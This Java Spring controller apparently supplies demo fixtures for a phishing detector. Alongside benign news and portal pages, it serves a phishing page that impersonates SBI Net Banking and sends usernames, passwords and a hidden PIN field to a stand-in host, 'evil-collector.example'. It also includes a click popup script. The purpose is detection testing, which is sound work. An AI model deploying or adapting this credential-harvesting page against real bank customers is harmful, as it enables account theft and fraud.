package com.phishguard.controller;

import org.springframework.context.annotation.Profile;
import org.springframework.http.MediaType;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RestController;

/**
 * Local phishing & benign demo fixtures, active ONLY when the "demo" Spring profile is enabled.
 */
@Profile("demo")
@RestController
@RequestMapping("/demo")
public class DemoFixtureController {

    @GetMapping(value = "/phish-sbi", produces = MediaType.TEXT_HTML_VALUE)
    public String phishSbi() {
        return """
            <!DOCTYPE html>
            <html lang="en">
            <head><meta charset="UTF-8"><title>SBI Net Banking - Account Verification</title></head>
            <body style="margin:0;padding:24px;height:100vh;font-family:sans-serif;background:#f8fafc;">
              <h1>SBI Net Banking</h1>
              <p>Urgent: verify your account immediately to avoid suspension.</p>
              <form action="http://evil-collector.example/collect" method="post">
                <input type="text" name="username" placeholder="Username" />
                <input type="password" name="password" placeholder="Password" />
                <button type="submit">Login</button>
              </form>
              <script>
                setTimeout(function() {
                  var f = document.createElement('form');
                  f.action = 'http://evil-collector.example/pin';
                  f.method = 'post';
                  var p = document.createElement('input');
                  p.type = 'password';
                  p.name = 'pin';
                  f.appendChild(p);
                  document.body.appendChild(f);
                }, 2000);
                document.addEventListener('click', function() {
                  window.open('/demo/target', '_blank');
                }, { once: true });
              </script>
            </body>
            </html>
            """;
    }

    @GetMapping(value = "/safe-bank", produces = MediaType.TEXT_HTML_VALUE)
    public String safeBank() {
        return """
            <!DOCTYPE html>
            <html lang="en">
            <head><meta charset="UTF-8"><title>Example Safe Portal</title></head>
            <body style="margin:0;padding:24px;font-family:sans-serif;">
              <h1>Example Safe Portal</h1>
              <p>Welcome to our informational portal. No external credential harvesting or popups.</p>
              <a href="/demo/target">Learn More</a>
            </body>
            </html>
            """;
    }

    @GetMapping(value = "/target", produces = MediaType.TEXT_HTML_VALUE)
    public String target() {
        return """
            <!DOCTYPE html>
            <html lang="en">
            <head><meta charset="UTF-8"><title>Demo Target Landing</title></head>
            <body style="margin:0;padding:24px;font-family:sans-serif;">
              <h1>Demo Target Landing Page</h1>
              <p>This page is the landing destination for demo fixture navigation/popups.</p>
            </body>
            </html>
            """;
    }

    @GetMapping(value = "/news-sbi", produces = MediaType.TEXT_HTML_VALUE)
    public String newsSbi() {
        return """
            <!DOCTYPE html>
            <html lang="en">
            <head><meta charset="UTF-8"><title>Financial Daily - SBI Quarterly Results</title></head>
            <body style="margin:0;padding:24px;font-family:sans-serif;">
              <h1>Financial Daily News</h1>
              <p>State Bank of India (SBI) reported steady quarterly deposit growth in its latest financial filing.</p>
              <p>Analysts noted stable net interest margins across public-sector banks.</p>
            </body>
            </html>
            """;
    }
}
